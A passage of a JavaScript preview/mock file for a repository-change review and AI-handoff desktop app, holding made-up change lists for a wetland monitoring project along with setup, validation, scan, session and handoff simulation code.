      ["wetland/__init__.py", "M", "导出新的采样器与单位校验工具", "done"],

      ["wetland/web/app.js", "M", "接入多站点切换与时间范围筛选", "done"],
      ["wetland/web/chart.js", "M", "优化水位折线图坐标刻度计算", "done"],
      ["wetland/web/dashboard.html", "M", "调整观测总览面板布局结构", "done"],
      ["wetland/web/styles.css", "M", "统一深浅主题下的曲线配色变量", "done"],
      ["wetland/web/filters.js", "A", "新增按岸段与仪器类型筛选逻辑", "done"],
      ["wetland/web/legend.js", "A", "", "pending"],
      ["wetland/web/timeline.js", "A", "添加逐日水位变化时间轴组件", "done"],
      ["wetland/web/legacy_plot.js", "D", "移除已弃用的旧版静态绘图脚本", "done"],
      ["wetland/web/old_theme.css", "D", "清理不再使用的旧样式表", "done"],
      ["wetland/web/components/gauge_card.js", "A", "新增单站点水尺读数卡片组件", "done"],
      ["wetland/web/components/tide_badge.js", "A", "", "pending"],
      ["wetland/web/components/station_list.js", "M", "展示各样点最近一次同步时间", "done"],
      ["wetland/web/utils/format.js", "R", "从 format_date.js 重命名并合并数值格式化", "done"],
      ["wetland/web/utils/units.js", "M", "补充厘米与毫米自动换算辅助函数", "done"],

      ["wetland/sensors/water_level.py", "M", "增加水位异常跳变平滑过滤", "done"],
      ["wetland/sensors/rainfall.py", "M", "修正翻斗雨量计累计清零边界条件", "done"],
      ["wetland/sensors/wind_speed.py", "M", "补充阵风峰值记录字段", "done"],
      ["wetland/sensors/humidity.py", "A", "新增空气湿度探头解析器", "done"],
      ["wetland/sensors/temperature.py", "M", "统一摄氏度小数保留精度", "done"],
      ["wetland/sensors/calibration.py", "M", "", "pending"],
      ["wetland/sensors/battery.py", "A", "新增低电量告警阈值检查", "done"],
      ["wetland/sensors/serial_port.py", "D", "移除不再维护的串口轮询旧实现", "done"],
      ["wetland/sensors/drivers/ultrasonic.py", "A", "新增超声波液位计驱动适配", "done"],
      ["wetland/sensors/drivers/barometer.py", "R", "从 pressure.py 重命名并整理接口", "done"],

      ["wetland/export/csv_writer.py", "M", "输出 CSV 时固定列顺序并附加单位表头", "done"],
      ["wetland/export/json_dump.py", "M", "补充导出元数据与时区标注", "done"],
      ["wetland/export/monthly_report.py", "A", "新增月度水位汇总报表生成器", "done"],
      ["wetland/export/chart_svg.py", "A", "支持离线导出矢量水位走势图", "done"],
      ["wetland/export/archive.py", "R", "从 pack.py 重命名并统一归档命名规则", "done"],
      ["wetland/export/legacy_xml.py", "D", "移除旧版 XML 导出模块", "done"],
      ["wetland/export/schema.json", "M", "更新观测记录导出字段说明", "done"],
      ["wetland/export/templates/summary.txt", "A", "新增纯文本月报汇总模板", "done"],

      ["scripts/plot-levels.sh", "A", "", "pending"],
      ["scripts/sync_logs.py", "M", "为本地日志同步补充断点续传标记", "done"],
      ["scripts/check_drift.py", "A", "新增传感器基线漂移巡检脚本", "done"],
      ["scripts/clean_cache.sh", "D", "删除过时的临时缓存清理脚本", "done"],
      ["scripts/export_week.sh", "M", "更新周报导出脚本的默认输出目录", "done"],
      ["scripts/verify_units.py", "M", "放宽历史归档文件中的单位大小写校验", "done"],

      ["docs/field_guide.md", "M", "补充东岸与西岸分岸采样说明", "done"],
      ["docs/sensor_setup.md", "M", "更新水尺安装与水平校准步骤", "done"],
      ["docs/sampling_interval.md", "A", "记录 45 秒常规采样间隔评估依据", "done"],
      ["docs/north_bank_notes.md", "A", "新增北岸旧水尺对照表文档", "done"],
      ["docs/water_scale.md", "R", "从 ruler_notes.md 重命名并补全刻度图例", "done"],
      ["docs/troubleshooting.md", "M", "添加低温环境读数排查条目", "done"],

      ["tests/test_gauge.py", "M", "更新采样间隔断言并覆盖默认单位标注", "done"],
      ["tests/test_rainfall.py", "M", "增加跨日累计雨量重置用例", "done"],
      ["tests/test_wind_speed.py", "M", "补充阵风峰值边界测试", "done"],
      ["tests/test_calibration.py", "A", "", "pending"],
      ["tests/test_csv_writer.py", "M", "验证导出列顺序与 UTF-8 编码", "done"],
      ["tests/test_monthly_report.py", "A", "新增月报统计汇总单元测试", "done"],
      ["tests/test_filters.py", "A", "覆盖网页端岸段筛选组合逻辑", "done"],
      ["tests/test_legacy_xml.py", "D", "随旧版 XML 导出模块一并移除测试", "done"],
      ["tests/fixtures/sample_readings.csv", "A", "新增脱敏观测读数测试样例", "done"]
    ];
    /* i18n-exempt-end */
    manyWarn.files = manyFileSpecs.map(function (spec) {
      return {
        path: spec[0],
        status: spec[1],
        summary: spec[2],
        explain_status: spec[3]
      };
    });
    // 文件也各带提交人，按文件夹分组展开后看得到每个文件是谁改的：scripts/ 和 docs/ 是 committers[1]，
    // tests/ 两人都改过，其余是 committers[0]。整个改动的那一行照旧取 manyWarn.committers。
    if (Array.isArray(manyWarn.committers) && manyWarn.committers.length > 1) {
      manyWarn.files.forEach(function (file) {
        var top = file.path.split("/")[0];
        var people = top === "scripts" || top === "docs" ? [manyWarn.committers[1]]
          : (top === "tests" ? manyWarn.committers.slice(0, 2) : [manyWarn.committers[0]]);
        file.committers = clone(people);
      });
    }
    localized(manyWarn, "title", "preview.warning_file_count", { count: manyWarn.files.length });
    manyWarn.explain_status = "pending";
    manyWarn.detail = "检测到仓库大范围改动（共 " + manyWarn.files.length + " 个文件），主要集中在 wetland/ 监测前端、传感器与导出模块，另有 5 个文件仍在分析中。已完成分析的改动未发现凭据读取或异常外传。";  // i18n: preview
    manyWarn.files.forEach(function (file) {
      var cKey = manyWarn.group + "/" + manyWarn.sha + "/" + file.path;
      if (mockState.mockChanges[cKey]) return;
      var diffRows;
      if (file.status === "A") {
        diffRows = [
          { kind: "hunk", text: "@@ -0,0 +1,4 @@" },
          { kind: "add", text: "# " + file.path },
          { kind: "add", text: "MODULE_VERSION = '2032.4'" },
          { kind: "add", text: "DEFAULT_UNIT = 'cm'" },
          { kind: "add", text: "SAMPLE_INTERVAL_SEC = 45" }
        ];
      } else if (file.status === "D") {
        diffRows = [
          { kind: "hunk", text: "@@ -1,3 +0,0 @@" },
          { kind: "del", text: "# Deprecated module: " + file.path },
          { kind: "del", text: "LEGACY_FORMAT = True" },
          { kind: "del", text: "POLL_SECONDS = 120" }
        ];
      } else if (file.status === "R") {
        diffRows = [
          { kind: "hunk", text: "@@ -1,3 +1,4 @@" },
          { kind: "ctx", text: "# Renamed to " + file.path },
          { kind: "del", text: "EXPORT_NAME = 'legacy'" },
          { kind: "add", text: "EXPORT_NAME = 'standard'" },
          { kind: "add", text: "NORMALIZE_UNIT = True" }
        ];
      } else {
        diffRows = [
          { kind: "hunk", text: "@@ -12,4 +12,5 @@" },
          { kind: "ctx", text: "# " + file.path },
          { kind: "del", text: "INTERVAL_SEC = 60" },
          { kind: "add", text: "INTERVAL_SEC = 45" },
          { kind: "add", text: "UNIT_LABEL = 'cm'" }
        ];
      }
      mockState.mockChanges[cKey] = {
        explain_status: file.explain_status,
        detail: file.explain_status === "pending"
          ? ""
          : (file.summary + "。未发现外部下载、凭据读取或异常脚本。"),  // i18n: preview
        diff: diffRows,
        diff_note: null
      };
      if (file.status === "D") localized(mockState.mockChanges[cKey], "diff_note", "preview.diff_note_deleted");
    });
    if (getQueryParam("focus") === null) {
      mockState.active_focus = "warning:" + manyWarn.sha;
    }
  }

  function localizeSetupProviders(st) {
    return st.providers.map(function (p) {
      var row = clone(p);
      if (!p.configured) row.error = setupMockMsg(DotBridgeI18n.lang(), "need_key");
      return row;
    });
  }

  function desktopInstalled(c) {
    return setupMock.handoff_options.some(function (o) { return o.id === c.id; });
  }

  function buildSetupBackendOptions(st) {
    var lang = st.language;
    var providers = localizeSetupProviders(st);
    var opts = [];
    st.cli.forEach(function (c) {
      var avail = Boolean(c.installed && c.version && c.logged_in !== false);   // backends.cli_usable
      if (c.installed || desktopInstalled(c) || st.backend === c.id) {   // backends.analysis_options: detected, greyed out when unusable
        opts.push({
          id: c.id,
          label: c.label,
          available: avail,
          detail: avail ? c.id + " " + c.version : setupMockMsg(lang, !c.installed ? "not_installed"
            : c.logged_in === false ? "signed_out" : "cannot_run")
        });
      }
    });
    providers.forEach(function (p) {
      if (p.configured || st.backend === p.id) {
        opts.push({
          id: p.id,
          label: p.label,
          available: Boolean(p.configured),
          detail: p.configured ? p.model : setupMockMsg(lang, "not_set_up")
        });
      }
    });
    opts.push({
      id: "none",
      label: setupMockMsg(lang, "no_ai_label"),
      available: true,
      detail: setupMockMsg(lang, "skip_notice")
    });
    return {
      backend: st.backend,
      options: opts,
      providers: providers
    };
  }

  function computeSetupReady(st) {
    return Boolean(
      st.python && st.python.available &&
      st.git && st.git.available &&
      st.gh && st.gh.available &&
      st.github && st.github.logged_in && st.github.plaintext === false &&
      st.identity && st.identity.source && st.identity.source !== "missing"
    );
  }

  // Match the display and credential binding with the address validated by apibackends.
  function apiBaseUrl(provider, value) {
    if (!["openai", "anthropic", "gemini"].includes(provider)) return null;
    var base = typeof value === "string" ? value.trim() : "";
    var prefix = mockHttps("");
    if (!base.startsWith(prefix) || base.length > 2048) return null;
    var rest = base.slice(prefix.length);
    if (!/^(?:[a-zA-Z0-9.-]+|\[[a-fA-F0-9:.]+\])(?::[0-9]+)?(?:\/[a-zA-Z0-9._~/-]*)?$/.test(rest)) return null;
    var host = rest.split("/")[0].toLowerCase().replace(/:443$/, "");
    try {
      var parsed = new URL(base);
      if (!host || parsed.port === "0" || parsed.host !== host) return null;
    } catch (_) {
      return null;
    }
    if (/\/\.{1,2}(?:\/|$)/.test(rest)) return null;
    var path = parsed.pathname.replace(/\/+$/, "").toLowerCase();
    if ((provider === "openai" && path.endsWith("/chat/completions")) ||
        (provider === "anthropic" && path.endsWith("/messages")) ||
        (provider === "gemini" && path.endsWith("/models"))) return null;
    return base.replace(/\/+$/, "");
  }

  var nextEntry = 0;
  function mockRequest(action, entry, key) {
    var preset = mockCatalog.find(function (p) { return p.id === entry.provider; });
    var row = setupMock.providers.find(function (p) { return p.id === entry.id; });
    if ((entry.id && !row) || (!preset && entry.provider !== "custom")) {
      return {ok: false, error: previewText("preview.provider_unknown")};
    }
    var base = apiBaseUrl(entry.format, entry.base_url);
    var error = mockApiError(row, key, entry, base);
    if (!error && action !== "save" && key && /fail|invalid|401/i.test(key)) error = "api_test_fail";
    if (error) return {ok: false, error: setupMockMsg(DotBridgeI18n.lang(), error)};
    if (action === "fetch") return {ok: true, models: ["sample-a", "sample-b"]};
    if (!entry.models || !entry.models.includes(entry.model) || entry.models.some(function (m) {
      return !/^[a-zA-Z0-9][a-zA-Z0-9._:/+-]{0,199}$/.test(m) || (entry.format === "gemini" && /[/:]/.test(m));
    })) return {ok: false, error: previewText("preview.invalid_args")};
    if (action === "test") return {ok: true};
    if (!row) {
      row = {id: "api-" + (++nextEntry).toString(16).padStart(8, "0")};
      setupMock.providers.push(row);
    }
    Object.assign(row, {base_url: base, configured: true, format: entry.format, provider: entry.provider,
      label: entry.label || (preset ? preset.label : new URL(base).hostname),
      model: entry.model, models: entry.models.slice()});
    return {ok: true, id: row.id};
  }

  function mockApiError(row, key, entry, base) {
    if (!base) return "api_url_invalid";
    if (!key) {
      if (!row || !row.configured) return "need_key";
      if (base !== row.base_url) return "api_need_key_for_url";
    } else if (!/^[!-~]{5,1800}$/.test(key) || [base, entry.label || ""].concat(entry.models || []).some(function (v) {
      return v.includes(key);
    })) return "api_key_invalid";
    return null;
  }

  function clone(obj) {
    return JSON.parse(JSON.stringify(obj));
  }

  function mockDisplayName(userId, group) {
    var remarks = mockState.remarks[group] || {};
    return remarks[userId] || userId;
  }

  function mockProjectFolder(g) {
    return { group: g.group, label: g.label, path: g.workdir || null,
      linked: Boolean(g.workdir), exists: Boolean(g.workdir && !g.folderMissing) };
  }

  // A row of client_group_project_folders: the folder, and the reminder tick linking from the setup wizard starts
  // with (as workdirCandidates gives it to the working folder card).
  function mockFolderRow(g) {
    var row = mockProjectFolder(g);
    row.session_hooks = g.session_hooks !== false;
    return row;
  }

  function findMockGroup(key) {
    if (!key) return null;
    var list = mockState.groups || [];
    for (var i = 0; i < list.length; i += 1) {
      if (list[i] && list[i].group === key) return list[i];
    }
    return null;
  }

  // Whether a made-up repository is public (repoinfo on the backend): by its name, for the preview.
  function mockExposure(slug) {
    var low = String(slug || "").toLowerCase();
    return low.indexOf("public") !== -1 ? "public" : low.indexOf("internal") !== -1 ? "internal" : "private";
  }

  function findMockGroupCasefold(key) {
    if (!key) return null;
    var low = String(key).toLowerCase();
    var list = mockState.groups || [];
    for (var i = 0; i < list.length; i += 1) {
      if (list[i] && String(list[i].group || "").toLowerCase() === low) return list[i];
    }
    return null;
  }

  function mockGroupLabel(key) {
    var g = findMockGroup(key);
    return (g && g.label) || key || "";
  }

  function syncMockCounts() {
    mockState.groups.forEach(function (g) {
      var msgs = mockState.messagesByGroup[g.group] || [];
      var warns = (mockState.warnings || []).filter(function (w) { return w.group === g.group; });
      g.unread = msgs.filter(function (m) { return Boolean(m.unread); }).length;
      g.new = msgs.filter(function (m) { return Boolean(m.unread && m.is_new); }).length;
      g.alarm = warns.length > 0;
      g.pending = msgs.filter(function (m) { return Boolean(m.pending); }).length + warns.length;
      if (g.reminder_follow !== false) {
        g.reminder_mode = mockState.reminder_mode;
      }
    });
    var warnTotal = (mockState.warnings || []).length;
    if (warnTotal > 0) {
      mockState.status = {
        level: "amber",
        code: "amber",
        line: previewCount("preview.status_changes_to_review", warnTotal),
        extra: []
      };
    } else {
      mockState.status = {
        level: "ok",
        code: "ok",
        line: previewText("preview.status_ok", { time: "13:36" }),
        extra: []
      };
    }
    mockState.status.scanning = getQueryParam("scan") === "running" || Date.now() < mockScanUntil;
  }

  // Preview of "Scan now": a scan runs for a moment, as the backend's does (?scan=running keeps it running);
  // ?scan=setup and ?scan=closed answer what the backend says when nothing scans.
  var mockScanUntil = 0;
  function mockScanNow() {
    var mode = getQueryParam("scan");
    if (mode === "setup" || mode === "closed") return Promise.resolve({ ok: true, code: mode });
    var queued = Date.now() < mockScanUntil;
    mockScanUntil = Date.now() + 1500;
    setTimeout(function () {
      if (window.DotBridgeV2 && window.DotBridgeV2.refresh) window.DotBridgeV2.refresh();
    }, 1600);
    return Promise.resolve({ ok: true, code: queued ? "queued" : "started" });
  }

  function computeMockPending() {
    var out = [];
    (mockState.warnings || []).forEach(function (w) {
      var row = {
        kind: "warning",
        group: w.group,
        label: mockGroupLabel(w.group),
        sha: w.sha,
        title: w.title,
        files: clone(w.files || []),
        explain_status: w.explain_status || "none",
        is_new: Boolean(w.is_new),
        queue_key: w.queue_key || ("warning:" + w.group + ":" + w.sha)
      };
      if (w.committers) row.committers = clone(w.committers);
      out.push(row);
    });
    Object.keys(mockState.messagesByGroup).forEach(function (groupName) {
      if (!findMockGroup(groupName)) return;
      var msgs = mockState.messagesByGroup[groupName] || [];
      msgs.forEach(function (m) {
        if (m.pending) {
          out.push({
            kind: "letter",
            group: groupName,
            label: mockGroupLabel(groupName),
            filename: m.filename,
            title: m.title,
            sender: m.sender,
            display_name: mockDisplayName(m.sender, groupName),
            departed: Boolean(m.departed),
            queue_key: m.queue_key,
            is_new: Boolean(m.is_new)
          });
        }
      });
    });
    return out;
  }

  function findMockMessageByQueueKey(queueKey) {
    var groupNames = Object.keys(mockState.messagesByGroup);
    for (var i = 0; i < groupNames.length; i += 1) {
      var msgs = mockState.messagesByGroup[groupNames[i]] || [];
      for (var j = 0; j < msgs.length; j += 1) {
        if (msgs[j].queue_key === queueKey) {
          return msgs[j];
        }
      }
    }
    return null;
  }

  function findLabel(list, id) {
    for (var i = 0; i < list.length; i += 1) {
      if (list[i].id === id) return list[i].label;
    }
    return id;
  }

  function buildMockGroupsSummary() {
    syncMockCounts();
    return mockState.groups.map(function (g) {
      var row = {
        group: g.group,
        label: g.label || g.group,
        me: g.me,
        unread: g.unread,
        new: typeof g.new === "number" ? g.new : 0,
        pending: g.pending,
        scanned_at: g.scanned_at,
        not_scanned: Boolean(g.not_scanned),
        last_activity: g.last_activity || null,
        scope: g.scope || "bridge",
        reminder_mode: g.reminder_follow !== false ? mockState.reminder_mode : (g.reminder_mode || mockState.reminder_mode),
        reminder_follow: g.reminder_follow !== false,
        auto_popup: g.auto_popup === true,
        readonly: Boolean(g.readonly),
        readonly_reason: g.readonly_reason || null,
        awaiting_write: Boolean(g.awaiting_write),
        error: g.error || null,
        exposure: g.exposure || "private",
        // Muted here, and whether the menu can mute it (bridgeadmin.can_mute).
        muted: g.muted === true,
        can_mute: !g.readonly,
        mute_reason: g.readonly ? "readonly" : null,
        auto_handoff: Boolean(g.auto_handoff && g.auto_handoff.on && g.auto_handoff.from.length),
        // As drawer_data (clientapi.group_order): the preview's groups are listed in that order already.
        band: g.band || (g.muted === true ? "muted" : "active"),
        alarm: g.alarm,
        shown_name: g.label || g.group,
        group_name: g.group_name || g.group.split("/").pop()
      };
      if (g.workdir) row.workdir = g.workdir;   // as drawer_data: only when one is linked
      if (g.info) row.info = clone(g.info);   // the group's reviewed GROUP.md
      if (g.renamed) row.renamed = true;
      return row;
    });
  }

  function validateBatchKeys(keys) {
    if (!Array.isArray(keys) || keys.length < 1 || keys.length > 50) {
      return false;
    }
    var seen = {};
    for (var i = 0; i < keys.length; i += 1) {
      var k = keys[i];
      if (typeof k !== "string" || !k || seen[k]) return false;
      seen[k] = true;
    }
    return true;
  }

  var HANDOFF_LABELS = { claude: "Claude", codex: "Codex", agy: "Antigravity", "claude-cli": "Claude Code CLI",
    "codex-cli": "Codex CLI", "agy-cli": "Antigravity CLI" };
  var HANDOFF_APP_FOLDER = { claude: "unverified", codex: "yes", agy: "no" };
  // Targets that can also go to a session already running in the working folder (swall/handoff.py RUNNING).
  var HANDOFF_RUNNING = ["claude", "claude-cli"];
  var mockHandoffPreviews = {};
  var mockHandoffCounter = 0;
  var mockDeviceFolder = null;

  // The one TargetView (swall/handoff.py targets()): every reader of handoff targets returns this shape. ai: the
  // AI tools this device has; saved: the saved target or null; backend: the analysis backend, for the suggestion.
  function mockTargetView(ai, saved, backend) {
    var options = (ai || []).map(function (o) {
      var cli = /-cli$/.test(o.id);
      return { id: o.id, label: o.label, kind: cli ? "cli" : "app",
        folder: cli ? "yes" : (HANDOFF_APP_FOLDER[o.id] || "no"),
        modes: HANDOFF_RUNNING.indexOf(o.id) !== -1 ? ["new", "running"] : ["new"], logged_in: null };
    });
    options.push({ id: "file", label: previewText("preview.handoff_target_file"), kind: "file", folder: "no",
      modes: ["folder"], logged_in: null });
    options.push({ id: "clipboard", label: previewText("preview.handoff_target_clipboard"), kind: "clipboard",
      folder: "no", modes: ["clipboard"], logged_in: null });
    var ids = options.map(function (o) { return o.id; });
    var chosen = typeof saved === "string" && saved ? saved : null;
    var def = chosen && ids.indexOf(chosen) !== -1 ? chosen : null;
    var missing = chosen && !def ? chosen : null;
    var aiIds = (ai || []).map(function (o) { return o.id; });
    var suggested = [backend, backend + "-cli"].filter(function (id) { return aiIds.indexOf(id) !== -1; })[0]
      || aiIds[0] || "file";
    return { options: options, default: def, default_missing: missing,
      default_missing_label: missing ? (HANDOFF_LABELS[missing] || previewText("preview.handoff_target_unknown")) : null,
      suggested: suggested };
  }

  function mockBackendLabel(id) {
    var entry = setupMock.providers.find(function (p) { return p.id === id; });
    return entry ? entry.label : findLabel(mockState.options, id);
  }

  function mockDrawerTargets() {
    return mockTargetView(mockState.handoff_options, mockState.handoff_default, mockState.backend);
  }

  // As webui.Api._clipboard_parts: a handoff's groups by repository, each copied on its own.
  function mockClipboardParts(groups) {
    var parts = [];
    groups.forEach(function (g) {
      var repo = g.group.split("/").slice(0, 2).join("/");
      var part = parts.filter(function (row) { return row.repo === repo; })[0];
      if (!part) parts.push(part = { repo: repo, groups: [] });
      part.groups.push(g.group);
    });
    return parts;
  }

  function mockHandoffOutcome(option, folder, mode, hooksOn) {
    if (mode === "running") {
      if (!folder) return { outcome: "failed", code: "no_workspace", error: previewText("preview.handoff_no_workspace") };
      if (!hooksOn) {
        return { outcome: "failed", code: "session_hooks_off", error: previewText("preview.handoff_session_hooks_off") };
      }
      return { outcome: "queued_for_session" };
    }
    if (option.kind === "file") return { outcome: "folder" };
    if (option.kind === "clipboard") return { outcome: "clipboard" };
    // As handoff.open_handoff: a target whose link takes no folder (the Antigravity app) needs none.
    if (!folder && option.folder !== "no") {
      return { outcome: "failed", code: "no_workspace", error: previewText("preview.handoff_no_workspace") };
    }
    if (handoffPreset === "fail") {
      return { outcome: "failed", code: "open_failed", error: previewText("preview.handoff_open_failed") };
    }
    return { outcome: option.kind === "cli" ? "started" : "prefilled" };
  }

  // The sessions recorded in a group's working folder, as handoff_sessions lists them: the default first, then the most
  // recently active. Without ?running= there is one.
  /* i18n-exempt-begin: preview user content (titles of AI sessions) */
  var MOCK_SESSIONS = [
    { title: "整理春季水位记录", ago: 300, can_wake: true, open: true },
    { title: "把北岸、东岸和芦苇样点的观测脚本合并成一个命令行工具，补上单位换算、断网重试与逐日汇总", ago: 1500,
      can_wake: true, open: true },
    { title: null, ago: 4000, can_wake: true, open: true },
    { title: "核对栈道里程", ago: 7200, can_wake: false, open: null }
  ];
  /* i18n-exempt-end */
  var mockSince = Date.now() / 1000;
  var mockClosedSessions = {};
  function mockSessions(group) {
    var groupObj = findMockGroup(group);
    if (!groupObj || !groupObj.workdir) return [];
    var at = mockState.groups.indexOf(groupObj);
    var rows = (runningPreset ? MOCK_SESSIONS : [{ title: null, ago: 300, can_wake: true, open: true }]).map(function (s, i) {
      return { id: ("0123456789abcdef0123" + (100 * at + i + 1000)).slice(0, 24), short: "1a2b" + (100 * at + i + 1000),
        title: s.title, folder: groupObj.workdir, group: group, tool: "claude-code", source: "startup",
        started_at: mockSince - s.ago - 5100, last_active: mockSince - s.ago, can_wake: s.can_wake, open: s.open,
        default: false };
    }).filter(function (s) { return !mockClosedSessions[s.id]; });
    var usual = rows.filter(function (s) { return s.open && s.can_wake; })[0] || rows.filter(function (s) { return s.open; })[0];
    if (usual) usual.default = true;
    return rows;
  }

  // What becomes of a letter sent to a session (?running=): its record changes, and the page is told to fetch it again
  // as the app would tell it. One that went elsewhere meanwhile is not waited for any more.
  function mockSessionMeets(record, group, filename, session) {
    function after(seconds, change) {
      setTimeout(function () {
        if (record.outcome !== "queued_for_session") return;
        change(Date.now() / 1000);
        if (window.DotBridgeV2 && window.DotBridgeV2.refresh) window.DotBridgeV2.refresh();
      }, seconds * 1000);
    }
    if (!session) return;
    if (runningPreset === "closed") {
      after(4, function () {
        mockClosedSessions[session.id] = true;
        Object.assign(record, { outcome: "unclaimed", code: "session_ended" });
      });
    } else if (session.can_wake && (runningPreset === "quick" || runningPreset === "busy")) {
      after(1, function (now) { record.rung_at = now; });
      after(runningPreset === "quick" ? 2 : 20, function (now) {
        Object.assign(record, { outcome: "claimed", claimed_at: now });
        DotBridgeData.clientMarkRead(group, filename);
      });
    }
  }

  // ?auto= (see the head of this file): letters sent to the AI by themselves, and how the first group is set for it.
  var autoPreset = nativeCard ? null : getQueryParam("auto");
  if (["on", "off", "no_workspace", "hooks_off", "no_session", "paused", "fail", "live"].indexOf(autoPreset) === -1) {
    autoPreset = null;
  }
  var mockAutoPaused = autoPreset === "paused";
  if (autoPreset) mockAutoLetters();

  function mockAutoRecord(title, change) {
    return Object.assign({ id: "rec-auto-" + (++mockHandoffCounter), at: Date.now() / 1000, target: "claude-cli",
      label: "Claude Code CLI", mode: "running", outcome: "queued_for_session", code: null, claimed_at: null,
      session: { short: "1a2b1000", title: title }, can_wake: true, rung_at: null, note: true, origin: "auto" }, change);
  }

  function mockAutoLetters() {
    var groupObj = mockState.groups[0];
    var letters = mockState.messagesByGroup[groupObj.group];
    var longName = "northern-marsh-tide-gauge-observatory-7";   // as long as an account's name can be
    groupObj.members.push(longName);
    groupObj.auto_handoff = { on: autoPreset !== "off", from: autoPreset === "off" ? ["reedfox"] : ["reedfox", longName] };
    if (autoPreset === "no_workspace") groupObj.workdir = null;
    groupObj.running_hooks = Boolean(groupObj.workdir) && autoPreset !== "hooks_off";
    var first = letters.filter(function (m) { return m.filename === "m1"; })[0];
    var model = letters.filter(function (m) { return m.filename === "m2"; })[0];
    var now = Date.now() / 1000;
    if (autoPreset === "live") {
      var record = mockAutoRecord(MOCK_SESSIONS[0].title, {});
      [[4, function (at) { record.at = at; first.handoffs = [record]; }],
        [5, function (at) { record.rung_at = at; }],
        [11, function (at) { Object.assign(record, { outcome: "claimed", claimed_at: at }); }]].forEach(function (step) {
        setTimeout(function () {
          step[1](Date.now() / 1000);
          if (window.DotBridgeV2 && window.DotBridgeV2.refresh) window.DotBridgeV2.refresh();
        }, step[0] * 1000);
      });
      return;
    }
    if (autoPreset !== "on") return;
    first.handoffs = [mockAutoRecord(MOCK_SESSIONS[0].title, { at: now - 60 })];
    model.handoffs = [mockAutoRecord(MOCK_SESSIONS[0].title, { at: now - 600, outcome: "claimed", claimed_at: now - 590 })];
    /* i18n-exempt-begin: preview user content (letters) */
    [
      { title: "雨量筒换新", handoffs: [mockAutoRecord(MOCK_SESSIONS[1].title, { at: now - 30, rung_at: now - 20 })] },
      { title: "潮位换算脚本", auto_held: { code: "pusher_other", who: longName } },
      { title: "东岸样点照片", auto_held: { code: "pusher_unknown", who: null } },
      { title: "清理旧数据目录", risk_level: "medium", auto_held: { code: "risk", who: null } },
      { title: "风向标读数", risk_level: null, key_points: [], auto_held: { code: "no_analysis", who: null } },
      { title: "周报格式", auto_held: { code: "group_alert", who: null } },
      { title: "芦苇高度记录", auto_held: { code: "no_session", who: null } },
      { title: "值班表", auto_held: { code: "paused", who: null } },
      { title: "浮标电池", auto_held: { code: "many", who: null } }
    ].forEach(function (sample, i) {
      var name = "a" + (i + 1);
      letters.push(Object.assign(clone(model), { key: groupObj.group + "/inbox/" + name, filename: name, from: "reedfox",
        sender: "reedfox", type: "提问", time: "2032-04-11T15:" + (10 + i) + ":00", summary: "请看一下“" + sample.title + "”。",
        queue_key: JSON.stringify([groupObj.group, name, mockHexHash("auto:" + name)]), handoffs: [] }, sample));
    });
    /* i18n-exempt-end */
  }

  // As client_auto_handoff answers.
  function mockAutoState(groupObj) {
    var rule = groupObj.auto_handoff || { on: false, from: [] };
    var why = !groupObj.workdir ? "no_workspace" : groupObj.running_hooks !== true ? "hooks_off"
      : groupObj.muted === true ? "muted" : autoPreset === "no_session" ? "no_session" : null;
    return clone({ ok: true, group: groupObj.group, on: rule.on, paused: mockAutoPaused,
      members: (groupObj.members || []).filter(function (name) { return name !== groupObj.me; }).map(function (name) {
        return { name: name, trusted: rule.from.indexOf(name) !== -1 };
      }), ready: !why, why: why });
  }

  // Whether an AI has got what was handed off: then it is marked as read (not for the folder or a copied prompt).
  function mockAiGotIt(outcome) {
    return outcome === "started" || outcome === "prefilled";
  }

  function runMockBatch(keys, action) {
    if (!validateBatchKeys(keys)) {
      return Promise.resolve({ ok: false, error: previewText("preview.invalid_args") });
    }
    var failed = [];
    var done = 0;
    var tasks = [];
    var chain = Promise.resolve();
    keys.forEach(function (key) {
      chain = chain.then(function () {
        var op = DotBridgeData.markRead(key);
        return Promise.resolve(op).then(function (res) {
          if (res && res.ok) {
            done += 1;
            if (Array.isArray(res.tasks)) tasks = tasks.concat(res.tasks);
          } else {
            failed.push({
              key: key,
              error: (res && res.error) || previewText("preview.op_failed")
            });
          }
        });
      });
    });
    return chain.then(function () {
      var message;
      if (!failed.length) {
        message = previewCount(action === "markRead" ? "preview.batch_read_done" : "preview.batch_handoff_done", done);
      } else if (done > 0) {
        message = previewText("preview.batch_partly_failed", { done: done, failed: failed.length });
      } else {
        message = previewCount("preview.batch_failed", failed.length);
      }
      var result = {
        ok: done > 0,
        done: done,
        failed: failed,
        message: message
      };
      if (tasks.length) result.tasks = tasks;
      if (!done) {
        result.error = (failed[0] && failed[0].error) || message;
      }
      return result;
    });
  }

  function bootMockIfNeeded() {
    if (mockBooted || isPywebviewPresent()) return;
    mockBooted = true;
    var listeners = readyListeners.slice();
    listeners.forEach(function (fn) {
      try {
        fn(false);
      } catch (_err) {
        // Isolate listener failures
      }
    });
  }

  var cardMotion = null;
  function newCardMotion(opened) {
    var card = document.querySelector(".drawer, .chat-window");
    var chat = card.classList.contains("chat-window");
    var rest = { transform: "translate3d(0,0,0)", opacity: 1 };
    // Full travel: the drawer slides in from / out past the screen edge, the
    // chat card rises and fades.
    var inset = chat
      ? { transform: "translate3d(0,var(--df-size-24),0) scale(0.97)", opacity: 0 }
      : { transform: "translate3d(calc(100% + var(--df-size-28)),0,0)", opacity: 0 };
    if (cardMotion) cardMotion.cancel();
    var duration = matchMedia("(prefers-reduced-motion: reduce)").matches ? 0 : (opened ? 500 : 300);
    cardMotion = card.animate(opened ? [inset, rest] : [rest, inset], {
      duration: duration, easing: opened ? "cubic-bezier(.2,.8,.2,1)" : "cubic-bezier(.4,0,.8,.4)", fill: "both"
    });
    return cardMotion;
  }

  // Device fixtures are isolated from groups and never open an assistant or a file.
  var deviceMode = getQueryParam("devices") || "disabled";
  var deviceNoticeDismissed = false;
  var deviceKey = "Fern/dot-bridge-remote-control";
  /* i18n-exempt-begin: preview user content (device names and the messages between them) */
  var desk = {id: "1".repeat(32), name: "书房台式", system: "Windows", public: "a".repeat(64)};
  var laptop = {id: "2".repeat(32), name: "笔记本", system: "Darwin", public: "b".repeat(64)};
  var deviceRequest = {id: "3".repeat(32), name: "小电脑", system: "Linux", public: "c".repeat(64),
    at: new Date().toISOString().split(".")[0] + "Z", proof: "f".repeat(64), request_hash: "d".repeat(64)};
  var deviceCode = "7K3M Q9TX";   // what the other computer shows
  var deviceTail = "e".repeat(64);
  var deviceMembers = deviceMode === "active" || deviceMode === "alarm" ? [desk, laptop] : [desk];
  var deviceRequests = [deviceRequest];
  var deviceReceipt = null;
  var previewCounter = 0;
  var deviceLetters = [
